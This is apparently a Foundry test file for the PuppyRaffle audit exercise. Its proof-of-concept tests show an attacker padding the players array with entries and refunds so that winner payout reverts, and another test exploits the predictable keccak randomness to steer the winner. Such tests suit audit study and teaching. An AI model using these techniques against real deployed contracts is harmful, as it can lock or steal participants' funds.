// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";
import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

contract TestPlayersLengthAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address player1 = address(1);
    address player2 = address(2);
    address player3 = address(3);
    address player4 = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_raffle_completion_attack(uint256 previousRaffleCompletions, uint256 activePlayers) public {
        // Set bounds for players and completed raffles to avoid network limitations like max tx gas limit
        previousRaffleCompletions = bound(previousRaffleCompletions, 0, 10);
        activePlayers = bound(activePlayers, 4, 156);

        // uint256 previousRaffleCompletions = 4;
        // uint256 activePlayers = 4;

        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;

        // Run X amount of raffles (generate random protocol fee amounts attacker needs to account for)
        for(uint256 i; i < previousRaffleCompletions; i++) {
            puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            puppyRaffle.selectWinner();
        }

        /* Attack contract by determining how long players.length needs to be to cause a revert
           for lack of funds and entering/requesting refunds until lenth reaches target */
        // Setup raffle with random amount of active players
        address[] memory currentPlayers = new address[](activePlayers);
        for(uint256 i; i < activePlayers; i++) {
            currentPlayers[i] = address(i + 1);
        }
        puppyRaffle.enterRaffle{ value: entranceFee * activePlayers }(currentPlayers);

        uint256 payablePlayers = (address(puppyRaffle).balance * 100) / entranceFee;
        uint256 playersLengthNeeded = (payablePlayers / 80) + 1;

        // Get players array length the long way
        address attacker = address(200);
        vm.deal(attacker, 100 ether);
        address[] memory attackerEntry = new address[](1);
        attackerEntry[0] = attacker;

        vm.startPrank(attacker);
        puppyRaffle.enterRaffle{ value: entranceFee }(attackerEntry);
        uint256 playersLength = puppyRaffle.getActivePlayerIndex(attacker) + 1;
        puppyRaffle.refund(playersLength - 1);
        vm.stopPrank();


        // Enter enough times to push players.length to the required size
        for(uint256 i = playersLength; i < playersLengthNeeded; i++) {
            address attacker = address(200 + i);
            vm.deal(attacker, 100 ether);
            address[] memory attackerEntry = new address[](1);
            attackerEntry[0] = attacker;

            vm.prank(attacker);
            puppyRaffle.enterRaffle{ value: entranceFee }(attackerEntry);
        }

        // Request refunds for all attacker entries
        for(uint i = playersLength; i < playersLengthNeeded; i++) {
            address attacker = address(200 + i);
            vm.deal(attacker, 1 ether);
            address[] memory attackerEntry = new address[](1);
            attackerEntry[0] = attacker;

            uint256 index = puppyRaffle.getActivePlayerIndex(attacker);
            vm.prank(attacker);
            puppyRaffle.refund(index);
        }

        // Verify raffle completion fails
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
        puppyRaffle.selectWinner();
    }

    function test_less_than_four_players_raffle_completion() public {
        // Complete first raffle with 4 players
        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Now that we have extra balance because of the 20% protocol fees from the first raffle
        // the second raffle can be completed with only 3 active players
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        // Refund a user
        vm.prank(address(1));
        puppyRaffle.refund(0);

        // Manipulate winner selection so address(0) isn't the selected winner
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isValidWinner = false;
        uint256 addressNum;
        for(uint256 i = 0; isValidWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            if(winnerIndex > 0 && winnerIndex <= 3) {
                console2.log('winning index: ', winnerIndex);
                console2.log('winning address: ', players[winnerIndex]);

                addressNum = i;
                isValidWinner = true;
            }
        }

        // Finish raffle with only 3 active users
        vm.prank(address(addressNum));
        puppyRaffle.selectWinner();
    }
}
